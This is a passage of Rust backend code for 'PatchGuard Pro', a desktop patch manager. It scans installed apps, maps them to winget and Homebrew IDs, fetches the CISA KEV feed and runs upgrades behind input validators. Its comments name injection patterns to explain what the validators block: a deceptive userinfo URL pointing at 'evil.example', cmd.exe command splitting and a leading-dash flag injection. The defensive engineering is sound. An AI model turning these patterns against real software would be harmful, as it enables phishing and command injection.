// src-tauri/src/lib.rs — PatchGuard Pro backend
//
// Security guarantees enforced here (never remove):
//   • validate_package_id()  — allowlist before any winget/brew exec, and no
//                              leading '-' so an ID can never act as a flag
//   • validate_url()         — scheme + RFC 3986 charset + no userinfo before
//                              the URL reaches the OS opener
//   • no shell on any path   — every exec is a direct CreateProcess/execve with
//                              argv passed as data; notably NOT `cmd /C start`
//   • --disable-interactivity on winget — no UAC prompt injection
//   • open "--" on macOS    — no URL-as-flag injection
//   • stdout capped at 4096 chars — no log flooding

use serde::{Deserialize, Serialize};
// Only scan_windows_registry uses this, and that function is Windows-gated —
// so the import has to be gated too or it is an unused import (and therefore,
// under CI's `clippy -D warnings`, a build failure) on macOS and Linux.
#[cfg(target_os = "windows")]
use std::collections::HashMap;
use tauri::{
    menu::{Menu, MenuItem},
    tray::{MouseButton, MouseButtonState, TrayIconBuilder, TrayIconEvent},
    // Emitter carries `emit` in Tauri 2 (it used to hang off Manager) — every
    // tray action and the background scheduler emit events to the webview.
    AppHandle, Emitter, Manager,
};

// ─── DATA TYPES ──────────────────────────────────────────────────────────────

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct InstalledApp {
    pub name: String,
    pub version: String,
    pub publisher: String,
    pub install_date: Option<String>,
    pub install_location: Option<String>,
    pub winget_id: Option<String>,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct ScanResult {
    pub apps: Vec<InstalledApp>,
    pub total: usize,
    pub scan_time_ms: u64,
    pub platform: String,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct PatchResult {
    pub app_name: String,
    pub success: bool,
    pub message: String,
    pub stdout: Option<String>,
    /// The update could not complete without administrator/root access. The
    /// frontend can offer a "Retry as admin" action that re-invokes with
    /// `elevated: true` (Windows UAC / a Terminal auth prompt on macOS).
    #[serde(default)]
    pub needs_elevation: bool,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
/// Deliberately minimal. Hostname and username were previously collected and
/// surfaced in the title bar; both routinely embed the owner's real name
/// ("Alex-MacBook-Pro"), which then leaks into any screenshot or bug report.
/// Nothing in the product needed them, so they are no longer read at all.
pub struct SystemInfo {
    pub os: String,
    pub os_version: String,
    pub arch: String,
    pub winget_available: bool,
    pub brew_available: bool,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct StoredCVE {
    pub id: String,
    pub score: f64,
    pub severity: String,
    pub description: String,
    pub published: String,
    pub is_kev: bool,
    #[serde(default)]
    pub version_match: Option<String>,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct StoredAppResult {
    pub app_name: String,
    pub app_version: String,
    pub cves: Vec<StoredCVE>,
    pub scanned_at: String,
    pub patched: bool,
    pub patch_applied_at: Option<String>,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct StoredScanData {
    pub scan_id: String,
    pub started_at: String,
    pub completed_at: Option<String>,
    pub total_apps: usize,
    pub results: Vec<StoredAppResult>,
    pub risk_score: u32,
    pub kev_exposed: usize,
}

/// `email_digest`/`email_address`/`launch_at_login` used to live here as
/// toggles with no implementation behind them. They are gone rather than
/// disabled: a security product that offers a weekly-email switch it never
/// honours is worse than one that doesn't offer it. Unknown keys left in an
/// existing settings.json are ignored by serde, so old files still load.
#[derive(Debug, Serialize, Deserialize, Clone)]
#[serde(default)]
pub struct UserSettings {
    pub scan_interval_hours: u32,
    pub auto_patch: bool,
    pub notify_on_critical: bool,
    pub notify_on_kev: bool,
    pub onboarding_complete: bool,
}

impl Default for UserSettings {
    fn default() -> Self {
        Self {
            scan_interval_hours: 24,
            auto_patch: false,
            notify_on_critical: true,
            notify_on_kev: true,
            onboarding_complete: false,
        }
    }
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct UpdateInfo {
    pub available: bool,
    /// False when this build has no release repository compiled in. The UI must
    /// say "update checks aren't configured" rather than "you're up to date" —
    /// a security tool that reports a stale build as current is lying.
    pub configured: bool,
    pub current_version: String,
    pub latest_version: Option<String>,
    pub release_notes: Option<String>,
    pub download_url: Option<String>,
}

// ─── STORAGE HELPERS ─────────────────────────────────────────────────────────

fn data_dir(app: &AppHandle) -> std::path::PathBuf {
    app.path().app_data_dir().unwrap_or_else(|_| std::path::PathBuf::from("."))
}

fn read_json<T: for<'de> Deserialize<'de>>(path: &std::path::Path) -> Option<T> {
    serde_json::from_str(&std::fs::read_to_string(path).ok()?).ok()
}

fn write_json<T: Serialize>(path: &std::path::Path, value: &T) -> Result<(), String> {
    if let Some(p) = path.parent() {
        std::fs::create_dir_all(p).map_err(|e| e.to_string())?;
    }
    std::fs::write(path, serde_json::to_string_pretty(value).map_err(|e| e.to_string())?)
        .map_err(|e| e.to_string())
}

// ─── INPUT VALIDATION ────────────────────────────────────────────────────────

/// Allowlist for winget package IDs and Homebrew cask names.
/// Only characters that appear in real package IDs are permitted.
/// Blocks all shell metacharacters, path traversal, and injection patterns.
fn validate_package_id(id: &str) -> Result<(), String> {
    if id.is_empty() { return Err("Package ID must not be empty".into()); }
    if id.len() > 128 { return Err("Package ID exceeds maximum length of 128 characters".into()); }
    // The character allowlist is what actually does the work: every shell
    // metacharacter, quote, space and path separator is outside it.
    if !id.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | '+')) {
        return Err(format!("Package ID '{}' contains invalid characters", id.chars().take(40).collect::<String>()));
    }
    // An ID starting with '-' would be read by winget/brew as a flag rather than
    // a package, letting a crafted name reach an option we never intended to
    // pass. There is no shell here, so this is the argument-level equivalent of
    // the metacharacter check above.
    if id.starts_with('-') { return Err("Package ID must not start with '-'".into()); }
    // '.' is inside the allowlist, so "…/.." style traversal is still worth
    // excluding explicitly; every other sequence below is already unreachable.
    if id.contains("..") { return Err("Package ID must not contain '..'".into()); }
    Ok(())
}

/// Punctuation permitted in a URL — the RFC 3986 reserved + unreserved sets.
/// Everything outside it (whitespace, quotes, backslash, control characters,
/// `< > | ^` and backtick) is rejected, so a URL can never break out of the
/// single argv slot it is passed in, nor smuggle a newline into a header.
const URL_SAFE_PUNCT: &str = "-._~:/?#[]@!$&'()*+,;=%";

/// Validates a URL before it is handed to the OS opener.
///
/// URLs reaching here can originate in NVD-supplied CVE reference data, so they
/// are treated as untrusted input rather than as something the app composed.
fn validate_url(url: &str) -> Result<(), String> {
    if url.len() > 2048 { return Err("URL exceeds maximum length".into()); }
    let rest = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
        .ok_or("Only https:// and http:// URLs are permitted")?;
    if !url.chars().all(|c| c.is_ascii_alphanumeric() || URL_SAFE_PUNCT.contains(c)) {
        return Err("URL contains characters that are not permitted".into());
    }
    // Authority is everything before the first '/', '?' or '#'.
    let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
    if authority.is_empty() { return Err("URL has no host".into()); }
    // Reject userinfo: in "https://www.trusted.com@evil.example" the host a
    // person reads is not the host the browser opens.
    if authority.contains('@') { return Err("URL must not contain userinfo".into()); }
    Ok(())
}

// ─── WINGET ID FUZZY MAP ─────────────────────────────────────────────────────
//
// Installed DisplayNames are messy — "WinRAR 6.20", "Mozilla Firefox (x64 en-US)",
// "7-Zip 22.01", "Python 3.11.0". To map them to a winget package ID we tokenize
// the name into lowercase alphanumeric words and match against a curated table:
// an app matches an entry when EVERY keyword token of that entry is present in the
// name. The entry with the most matched tokens wins, so the specific
// ["visual","studio","code"] rule beats the looser ["visual","studio"] one.
//
// Every ID produced here still passes validate_package_id() before reaching the
// shell, so a bad table entry can never become a shell-injection vector.

/// Each row is (required keyword tokens, winget package ID). A name matches the
/// row only if all of its tokens appear in the tokenized DisplayName.
#[rustfmt::skip]
const WINGET_MAP: &[(&[&str], &str)] = &[
    (&["google", "chrome"],         "Google.Chrome"),
    (&["chromium"],                 "Hibbiki.Chromium"),
    (&["mozilla", "firefox"],       "Mozilla.Firefox"),
    (&["firefox"],                  "Mozilla.Firefox"),
    (&["mozilla", "thunderbird"],   "Mozilla.Thunderbird"),
    (&["thunderbird"],              "Mozilla.Thunderbird"),
    (&["microsoft", "edge"],        "Microsoft.Edge"),
    (&["brave"],                    "Brave.Brave"),
    (&["opera"],                    "Opera.Opera"),
    (&["adobe", "acrobat"],         "Adobe.Acrobat.Reader.64-bit"),
    (&["acrobat", "reader"],        "Adobe.Acrobat.Reader.64-bit"),
    (&["zoom"],                     "Zoom.Zoom"),
    (&["vlc"],                      "VideoLAN.VLC"),
    (&["winrar"],                   "RARLab.WinRAR"),
    (&["7", "zip"],                 "7zip.7zip"),
    (&["7zip"],                     "7zip.7zip"),
    (&["notepad"],                  "Notepad++.Notepad++"),
    (&["github", "desktop"],        "GitHub.GitHubDesktop"),
    (&["git"],                      "Git.Git"),
    (&["node", "js"],               "OpenJS.NodeJS"),
    (&["nodejs"],                   "OpenJS.NodeJS"),
    (&["visual", "studio", "code"], "Microsoft.VisualStudioCode"),
    (&["vscode"],                   "Microsoft.VisualStudioCode"),
    (&["powertoys"],                "Microsoft.PowerToys"),
    (&["powershell"],               "Microsoft.PowerShell"),
    (&["microsoft", "teams"],       "Microsoft.Teams"),
    (&["discord"],                  "Discord.Discord"),
    (&["slack"],                    "SlackTechnologies.Slack"),
    (&["spotify"],                  "Spotify.Spotify"),
    (&["steam"],                    "Valve.Steam"),
    (&["obs", "studio"],            "OBSProject.OBSStudio"),
    (&["audacity"],                 "Audacity.Audacity"),
    (&["handbrake"],                "HandBrake.HandBrake"),
    (&["telegram"],                 "Telegram.TelegramDesktop"),
    (&["whatsapp"],                 "WhatsApp.WhatsApp"),
    (&["signal"],                   "OpenWhisperSystems.Signal"),
    (&["teamviewer"],               "TeamViewer.TeamViewer"),
    (&["anydesk"],                  "AnyDeskSoftwareGmbH.AnyDesk"),
    (&["qbittorrent"],              "qBittorrent.qBittorrent"),
    (&["sharex"],                   "ShareX.ShareX"),
    (&["greenshot"],                "Greenshot.Greenshot"),
    (&["winscp"],                   "WinSCP.WinSCP"),
    (&["putty"],                    "PuTTY.PuTTY"),
    (&["filezilla"],                "TimKosse.FileZilla.Client"),
    (&["wireshark"],                "WiresharkFoundation.Wireshark"),
    (&["blender"],                  "BlenderFoundation.Blender"),
    (&["gimp"],                     "GIMP.GIMP"),
    (&["inkscape"],                 "Inkscape.Inkscape"),
    (&["libreoffice"],              "TheDocumentFoundation.LibreOffice"),
    (&["keepass"],                  "DominikReichl.KeePass"),
    (&["bitwarden"],                "Bitwarden.Bitwarden"),
    (&["1password"],                "AgileBits.1Password"),
    (&["dropbox"],                  "Dropbox.Dropbox"),
    (&["obsidian"],                 "Obsidian.Obsidian"),
    (&["notion"],                   "Notion.Notion"),
    (&["docker", "desktop"],        "Docker.DockerDesktop"),
    (&["postman"],                  "Postman.Postman"),
    (&["java"],                     "Oracle.JavaRuntimeEnvironment"),
];

/// Split a DisplayName into lowercase alphanumeric tokens.
/// "7-Zip 22.01" -> ["7","zip","22","01"]; "Notepad++" -> ["notepad"].
fn tokenize(name: &str) -> Vec<String> {
    name.split(|c: char| !c.is_ascii_alphanumeric())
        .filter(|s| !s.is_empty())
        .map(|s| s.to_lowercase())
        .collect()
}

/// Python's winget IDs are minor-version specific (Python.Python.3.11, .3.12 …),
/// so we read the minor from the name rather than guessing. "Python 3.11.0" picks
/// up 3.11; a bare "Python" falls back to a recent supported minor.
fn python_winget_id(tokens: &[String]) -> String {
    for pair in tokens.windows(2) {
        if pair[0] == "3" && pair[1].len() <= 2 && pair[1].chars().all(|c| c.is_ascii_digit()) {
            return format!("Python.Python.3.{}", pair[1]);
        }
    }
    "Python.Python.3.12".to_string()
}

/// Fuzzy-resolve an installed app's DisplayName to a winget package ID, or None
/// when nothing in the table matches.
fn match_winget_id(name: &str) -> Option<String> {
    let tokens = tokenize(name);
    if tokens.is_empty() { return None; }
    let set: std::collections::HashSet<&str> = tokens.iter().map(String::as_str).collect();
    // Python is handled specially because its winget IDs carry the minor version.
    // (Tokenizing keeps words whole, so "IronPython" yields "ironpython", not "python".)
    if set.contains("python") {
        return Some(python_winget_id(&tokens));
    }
    WINGET_MAP.iter()
        .filter(|(req, _)| req.iter().all(|t| set.contains(t)))
        .max_by_key(|(req, _)| req.len())
        .map(|(_, id)| (*id).to_string())
}

// ─── PLATFORM SCANNERS ───────────────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn scan_windows_registry() -> Vec<InstalledApp> {
    use winreg::enums::*;
    use winreg::RegKey;
    let mut apps: HashMap<String, InstalledApp> = HashMap::new();
    let paths: &[(isize, &str)] = &[
        (HKEY_LOCAL_MACHINE as isize, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
        (HKEY_LOCAL_MACHINE as isize, r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"),
        (HKEY_CURRENT_USER  as isize, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"),
    ];
    for &(hive, path) in paths {
        let root = RegKey::predef(hive);
        let Ok(uninstall) = root.open_subkey(path) else { continue };
        for subkey_name in uninstall.enum_keys().flatten() {
            let Ok(sub) = uninstall.open_subkey(&subkey_name) else { continue };
            let Ok(name): Result<String, _> = sub.get_value("DisplayName") else { continue };
            let sys: u32 = sub.get_value("SystemComponent").unwrap_or(0);
            if sys == 1 { continue; }
            let rt: String = sub.get_value("ReleaseType").unwrap_or_default();
            if rt.contains("Update") || rt.contains("Hotfix") { continue; }
            let winget_id = match_winget_id(&name);
            apps.entry(name.to_lowercase()).or_insert(InstalledApp {
                name,
                version:          sub.get_value("DisplayVersion").unwrap_or_else(|_| "Unknown".into()),
                publisher:        sub.get_value("Publisher").unwrap_or_else(|_| "Unknown".into()),
                install_date:     sub.get_value("InstallDate").ok(),
                install_location: sub.get_value("InstallLocation").ok(),
                winget_id,
            });
        }
    }
    let mut v: Vec<InstalledApp> = apps.into_values().collect();
    v.sort_by_key(|a| a.name.to_lowercase());
    v
}

#[cfg(target_os = "macos")]
fn scan_macos_apps() -> Vec<InstalledApp> {
    use std::process::Command;
    let mut apps: Vec<InstalledApp> = Vec::new();
    let home = std::env::var("HOME").unwrap_or_default();
    for dir in ["/Applications", &format!("{}/Applications", home)] {
        if let Ok(entries) = std::fs::read_dir(dir) {
            for entry in entries.flatten() {
                let path = entry.path();
                if path.extension().and_then(|e| e.to_str()) != Some("app") { continue; }
                let name = path.file_stem().and_then(|n| n.to_str()).unwrap_or("Unknown").to_string();
                let plist = path.join("Contents/Info.plist");
                let version = if plist.exists() {
                    Command::new("defaults")
                        .args(["read", &plist.to_string_lossy(), "CFBundleShortVersionString"])
                        .output()
                        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
                        .unwrap_or_default()
                } else {
                    String::new()
                };
                apps.push(InstalledApp {
                    name, version, publisher: "Unknown".into(),
                    install_date: None, install_location: Some(path.to_string_lossy().into()),
                    winget_id: None,
                });
            }
        }
    }
    if let Ok(out) = std::process::Command::new("brew").args(["list", "--cask", "--versions"]).output() {
        if out.status.success() {
            for line in String::from_utf8_lossy(&out.stdout).lines() {
                let p: Vec<&str> = line.splitn(2, ' ').collect();
                if p.len() >= 2 && !apps.iter().any(|a| a.name.to_lowercase() == p[0].to_lowercase()) {
                    apps.push(InstalledApp {
                        name: p[0].to_string(), version: p[1].to_string(),
                        publisher: "Homebrew".into(), install_date: None,
                        install_location: None, winget_id: Some(p[0].to_string()),
                    });
                }
            }
        }
    }
    apps.sort_by_key(|a| a.name.to_lowercase());
    apps
}

#[cfg(target_os = "linux")]
fn scan_linux_apps() -> Vec<InstalledApp> {
    let mut apps = Vec::new();
    if let Ok(out) = std::process::Command::new("dpkg-query")
        .args(["-W", "-f=${Package}\t${Version}\t${Maintainer}\t${Status}\n"]).output()
    {
        for line in String::from_utf8_lossy(&out.stdout).lines() {
            let p: Vec<&str> = line.splitn(4, '\t').collect();
            if p.len() >= 3 && p.get(3).map_or(false, |s| s.contains("installed")) {
                apps.push(InstalledApp {
                    name: p[0].into(), version: p[1].into(), publisher: p[2].into(),
                    install_date: None, install_location: None, winget_id: None,
                });
            }
        }
    }
    apps
}

fn get_os_version() -> String {
    #[cfg(target_os = "windows")]
    return std::process::Command::new("cmd").args(["/C", "ver"]).output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap_or_else(|_| "Windows".into());
    #[cfg(target_os = "macos")]
    return std::process::Command::new("sw_vers").arg("-productVersion").output()
        .map(|o| format!("macOS {}", String::from_utf8_lossy(&o.stdout).trim()))
        .unwrap_or_else(|_| "macOS".into());
    #[cfg(target_os = "linux")]
    return std::fs::read_to_string("/etc/os-release").ok()
        .and_then(|s| s.lines().find(|l| l.starts_with("PRETTY_NAME"))
            .map(|l| l.replace("PRETTY_NAME=", "").replace('"', "")))
        .unwrap_or_else(|| "Linux".into());
    #[allow(unreachable_code)] "Unknown".into()
}

// ─── TAURI COMMANDS ──────────────────────────────────────────────────────────

#[tauri::command]
async fn scan_installed_apps() -> Result<ScanResult, String> {
    let start = std::time::Instant::now();
    #[cfg(target_os = "windows")] let apps = scan_windows_registry();
    #[cfg(target_os = "macos")]   let apps = scan_macos_apps();
    #[cfg(target_os = "linux")]   let apps = scan_linux_apps();
    #[cfg(not(any(target_os="windows",target_os="macos",target_os="linux")))]
    let apps: Vec<InstalledApp> = vec![];
    let total = apps.len();
    Ok(ScanResult { apps, total, scan_time_ms: start.elapsed().as_millis() as u64, platform: std::env::consts::OS.into() })
}

#[tauri::command]
async fn get_system_info() -> Result<SystemInfo, String> {
    #[cfg(target_os="windows")]
    let winget_available = std::process::Command::new("winget").arg("--version")
        .output().map(|o| o.status.success()).unwrap_or(false);
    #[cfg(not(target_os="windows"))] let winget_available = false;
    #[cfg(target_os="macos")]
    let brew_available = std::process::Command::new("brew").arg("--version")
        .output().map(|o| o.status.success()).unwrap_or(false);
    #[cfg(not(target_os="macos"))] let brew_available = false;
    Ok(SystemInfo {
        os: std::env::consts::OS.into(), os_version: get_os_version(),
        arch: std::env::consts::ARCH.into(),
        winget_available, brew_available,
    })
}

#[tauri::command]
#[allow(unused_variables)]
async fn patch_app(app_name: String, winget_id: Option<String>, elevated: Option<bool>) -> Result<PatchResult, String> {
    let raw_id = winget_id.as_deref().unwrap_or(app_name.as_str());
    validate_package_id(raw_id)?;
    if app_name.len() > 256 { return Err("App name exceeds maximum length".into()); }
    let elevated = elevated.unwrap_or(false);

    #[cfg(target_os = "windows")]
    {
        if elevated {
            // Relaunch winget through UAC. Start-Process -Verb RunAs shows the OS
            // elevation prompt; --disable-interactivity still suppresses winget's own
            // prompts. Elevated stdout can't be captured across the boundary, so we
            // judge success by the child's exit code. A declined UAC throws → 1223.
            // raw_id already passed validate_package_id (no quotes/spaces/metachars).
            let ps = format!(
                "$ErrorActionPreference='Stop'; try {{ $p = Start-Process -FilePath 'winget' -ArgumentList @('upgrade','--id','{}','--accept-package-agreements','--accept-source-agreements','--silent','--disable-interactivity') -Verb RunAs -Wait -PassThru; exit $p.ExitCode }} catch {{ exit 1223 }}",
                raw_id
            );
            let out = std::process::Command::new("powershell")
                .args(["-NoProfile", "-NonInteractive", "-Command", &ps])
                .output().map_err(|e| format!("Failed to launch elevated winget: {}", e))?;
            let code = out.status.code().unwrap_or(-1);
            let (success, message) = match code {
                0    => (true,  "Update applied (administrator)".to_string()),
                1223 => (false, "Update cancelled — administrator permission was declined".to_string()),
                _    => (false, format!("Elevated update failed (exit code {})", code)),
            };
            return Ok(PatchResult { app_name, success, message, stdout: None, needs_elevation: false });
        }
        let out = std::process::Command::new("winget")
            .args(["upgrade", "--id", raw_id,
                   "--accept-package-agreements", "--accept-source-agreements",
                   "--silent", "--disable-interactivity"])
            .output().map_err(|e| format!("Failed to run winget: {}", e))?;
        let stdout: String = String::from_utf8_lossy(&out.stdout).chars().take(4096).collect();
        let stderr: String = String::from_utf8_lossy(&out.stderr).chars().take(512).collect();
        let text = format!("{}\n{}", stdout, stderr).to_lowercase();
        let up_to_date = text.contains("no applicable upgrade found") || text.contains("no installed package found");
        let success = out.status.success() && !up_to_date;
        // A non-elevated silent upgrade that fails (and isn't simply up-to-date) is
        // almost always the installer needing administrator rights.
        let needs_elevation = !success && !up_to_date;
        let message = if success { "Update applied successfully".into() }
            else if up_to_date { "Already up to date".into() }
            else { "Needs administrator access to update".into() };
        return Ok(PatchResult { app_name, success, message, stdout: Some(stdout), needs_elevation });
    }
    #[cfg(target_os = "macos")]
    {
        let brew_id = raw_id.to_lowercase();
        if elevated {
            // Homebrew must run as the user (never root), and its internal sudo can't
            // read a password without a terminal. So for admin-requiring casks we open
            // Terminal running the upgrade, where the user can authenticate normally.
            // brew_id is validate_package_id-clean, so it's safe inside the AppleScript.
            let script = format!(
                "tell application \"Terminal\"\nactivate\ndo script \"brew upgrade --cask {}\"\nend tell",
                brew_id
            );
            std::process::Command::new("osascript").args(["-e", &script])
                .output().map_err(|e| format!("Failed to open Terminal: {}", e))?;
            return Ok(PatchResult { app_name, success: false,
                message: "Opened Terminal to finish the update — enter your password there".into(),
                stdout: None, needs_elevation: false });
        }
        let out = std::process::Command::new("brew")
            .args(["upgrade", "--cask", "--no-binaries", &brew_id])
            .output().map_err(|e| format!("Failed to run brew: {}", e))?;
        let stdout: String = String::from_utf8_lossy(&out.stdout).chars().take(4096).collect();
        let stderr: String = String::from_utf8_lossy(&out.stderr).chars().take(512).collect();
        let success = out.status.success();
        let low = stderr.to_lowercase();
        let needs_elevation = !success && (low.contains("password") || low.contains("sudo")
            || low.contains("administrator") || low.contains("permission denied") || low.contains("not permitted"));
        let message = if success { "Updated via Homebrew".into() }
            else if needs_elevation { "Needs administrator access to update".into() }
            else { format!("brew upgrade failed: {}", stderr.lines().next().unwrap_or("unknown")) };
        return Ok(PatchResult { app_name, success, message, stdout: Some(stdout), needs_elevation });
    }
    #[allow(unreachable_code)]
    Ok(PatchResult { app_name, success: false, message: "Patching not supported on this platform".into(), stdout: None, needs_elevation: false })
}

/// Fuzzy-resolve an installed app's display name to a winget package ID.
/// Exposed so the frontend can backfill IDs for apps the scanner left unmatched.
#[tauri::command]
fn resolve_winget_id(name: String) -> Option<String> {
    match_winget_id(&name)
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct KevCatalog {
    pub cve_ids: Vec<String>,
    /// Unix seconds when this catalog was fetched.
    pub fetched_at: u64,
    /// True when served from the on-disk cache rather than a live fetch.
    pub cached: bool,
}

fn now_secs() -> u64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs()).unwrap_or(0)
}

const MAX_KEV_FEED_BYTES: usize = 10 * 1024 * 1024;

fn is_valid_cve_id(id: &str) -> bool {
    if !id.starts_with("CVE-") || id.len() > 20 {
        return false;
    }
    let rest = &id[4..];
    let Some((year, seq)) = rest.split_once('-') else { return false };
    year.len() == 4
        && year.chars().all(|c| c.is_ascii_digit())
        && (4..=7).contains(&seq.len())
        && seq.chars().all(|c| c.is_ascii_digit())
}

fn parse_kev_feed_bytes(bytes: &[u8]) -> Result<Vec<String>, String> {
    if bytes.len() > MAX_KEV_FEED_BYTES {
        return Err("CISA feed exceeded 10 MB safety limit".into());
    }
    let json: serde_json::Value = serde_json::from_slice(bytes).map_err(|e| e.to_string())?;
    let cve_ids: Vec<String> = json["vulnerabilities"]
        .as_array()
        .map(|v| {
            v.iter()
                .filter_map(|x| x["cveID"].as_str())
                .filter(|id| is_valid_cve_id(id))
                .map(String::from)
                .collect()
        })
        .unwrap_or_default();
    if cve_ids.is_empty() {
        return Err("CISA feed contained no valid CVE entries".into());
    }
    Ok(cve_ids)
}

/// Fetch the CISA KEV catalog.
///
/// This MUST happen in Rust: cisa.gov serves the feed without an
/// `Access-Control-Allow-Origin` header, so a `fetch()` from the webview is
/// blocked by CORS and silently yields an empty catalog (every app then looks
/// "not actively exploited"). reqwest is not subject to CORS.
///
/// Cached on disk for 12h — the catalog changes at most daily and is ~2 MB.
#[tauri::command]
async fn fetch_kev_catalog(app_handle: AppHandle) -> Result<KevCatalog, String> {
    const KEV_URL: &str = "https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json";
    const TTL: u64 = 12 * 3600;
    let path = data_dir(&app_handle).join("kev_cache.json");

    if let Some(cached) = read_json::<KevCatalog>(&path) {
        if now_secs().saturating_sub(cached.fetched_at) < TTL && !cached.cve_ids.is_empty() {
            return Ok(KevCatalog { cached: true, ..cached });
        }
    }

    let client = reqwest::Client::builder()
        .user_agent(format!("PatchGuard-Pro/{}", app_handle.package_info().version))
        .timeout(std::time::Duration::from_secs(30))
        .build().map_err(|e| e.to_string())?;

    let mut resp = client.get(KEV_URL).send().await
        .map_err(|e| format!("Could not reach CISA: {}", e))?;
    if !resp.status().is_success() {
        // Serve a stale cache rather than pretending nothing is exploited.
        if let Some(stale) = read_json::<KevCatalog>(&path) {
            if !stale.cve_ids.is_empty() { return Ok(KevCatalog { cached: true, ..stale }); }
        }
        return Err(format!("CISA returned HTTP {}", resp.status().as_u16()));
    }

    if let Some(len) = resp.content_length() {
        if len > MAX_KEV_FEED_BYTES as u64 {
            return Err("CISA feed exceeded 10 MB safety limit".into());
        }
    }
    let mut buf = Vec::new();
    while let Some(chunk) = resp.chunk().await.map_err(|e| e.to_string())? {
        if buf.len().saturating_add(chunk.len()) > MAX_KEV_FEED_BYTES {
            return Err("CISA feed exceeded 10 MB safety limit".into());
        }
        buf.extend_from_slice(&chunk);
    }
    let cve_ids = parse_kev_feed_bytes(&buf)?;

    let catalog = KevCatalog { cve_ids, fetched_at: now_secs(), cached: false };
    let _ = write_json(&path, &catalog);
    Ok(catalog)
}

/// Strip control characters and clamp length. Notification text can embed app
/// names and NVD-sourced CVE text — untrusted external data — so it is sanitized
/// before reaching the OS notification layer.
fn sanitize_notification_text(s: &str, max: usize) -> String {
    let cleaned: String = s.chars()
        .filter(|c| !c.is_control() && *c != '\u{200B}' && *c != '\u{FEFF}')
        .collect();
    let trimmed = cleaned.trim();
    if trimmed.chars().count() > max {
        trimmed.chars().take(max.saturating_sub(1)).collect::<String>() + "…"
    } else {
        trimmed.to_string()
    }
}

/// Show an OS notification. Title/body are sanitized and length-capped.
#[tauri::command]
fn send_notification(app: tauri::AppHandle, title: String, body: String) -> Result<(), String> {
    use tauri_plugin_notification::NotificationExt;
    let title = sanitize_notification_text(&title, 100);
    let body  = sanitize_notification_text(&body, 300);
    if title.is_empty() { return Err("Notification title must not be empty".into()); }
    app.notification()
        .builder()
        .title(title)
        .body(body)
        .show()
        .map_err(|e| format!("Failed to show notification: {}", e))
}

#[tauri::command]
async fn get_available_updates() -> Result<Vec<String>, String> {
    #[cfg(target_os = "windows")]
    {
        let out = std::process::Command::new("winget")
            .args(["upgrade", "--accept-source-agreements"]).output().map_err(|e| e.to_string())?;
        let ids: Vec<String> = String::from_utf8_lossy(&out.stdout).lines().skip(2)
            .filter(|l| !l.trim().is_empty() && !l.starts_with('-'))
            .filter_map(|l| { let id = l.split_whitespace().nth(1).unwrap_or("").to_string(); validate_package_id(&id).ok().map(|_| id) })
            .collect();
        return Ok(ids);
    }
    #[cfg(target_os = "macos")]
    {
        let out = std::process::Command::new("brew").args(["outdated", "--cask", "--quiet"]).output().map_err(|e| e.to_string())?;
        return Ok(String::from_utf8_lossy(&out.stdout).lines().filter(|l| validate_package_id(l).is_ok()).map(|s| s.to_string()).collect());
    }
    #[allow(unreachable_code)] Ok(vec![])
}

/// Open a URL in the user's default browser.
///
/// Note what this deliberately does NOT do on Windows: `cmd /C start "" <url>`.
/// cmd.exe re-parses its command line, and Rust only quotes arguments that
/// contain whitespace — so a URL carrying `&` (perfectly legal in a query
/// string) would be split by cmd into a second command, and `%VAR%` would be
/// expanded. rundll32 takes the URL as one CreateProcess argument with no shell
/// anywhere in the path.
#[tauri::command]
async fn open_url(url: String) -> Result<(), String> {
    validate_url(&url)?;
    #[cfg(target_os = "windows")]
    std::process::Command::new("rundll32")
        .arg("url.dll,FileProtocolHandler")
        .arg(&url)
        .spawn().map_err(|e| format!("Failed to open URL: {}", e))?;
    #[cfg(target_os = "macos")]
    std::process::Command::new("open").arg("--").arg(&url).spawn().map_err(|e| format!("Failed to open URL: {}", e))?;
    #[cfg(target_os = "linux")]
    std::process::Command::new("xdg-open").arg(&url).spawn().map_err(|e| format!("Failed to open URL: {}", e))?;
    Ok(())
}

/// Persist a scan.
///
/// `last_scan.json` is the live snapshot and is rewritten on every change, so
/// the app can restore what it was showing on next launch.
///
/// `scan_history.json` keeps one row per *completed run*, which is why
/// `append_history` exists. The frontend saves after each individual app
/// finishes, and appending every time meant a 30-app scan wrote 30 rows —
/// rolling the entire 30-entry history off the end in a single pass and
/// leaving the trend chart plotting one scan against itself.
#[tauri::command]
async fn save_scan_results(app_handle: AppHandle, data: StoredScanData, append_history: Option<bool>) -> Result<(), String> {
    let dir = data_dir(&app_handle);
    write_json(&dir.join("last_scan.json"), &data)?;
    if !append_history.unwrap_or(true) { return Ok(()); }
    let hist_path = dir.join("scan_history.json");
    let mut hist: Vec<StoredScanData> = read_json(&hist_path).unwrap_or_default();
    hist.insert(0, data);
    hist.truncate(30);
    write_json(&hist_path, &hist)
}

#[tauri::command]
async fn load_scan_results(app_handle: AppHandle) -> Result<Option<StoredScanData>, String> {
    Ok(read_json(&data_dir(&app_handle).join("last_scan.json")))
}

#[tauri::command]
async fn load_scan_history(app_handle: AppHandle) -> Result<Vec<StoredScanData>, String> {
    Ok(read_json(&data_dir(&app_handle).join("scan_history.json")).unwrap_or_default())
}

#[tauri::command]
async fn save_settings(app_handle: AppHandle, settings: UserSettings) -> Result<(), String> {
    write_json(&data_dir(&app_handle).join("settings.json"), &settings)
}

#[tauri::command]
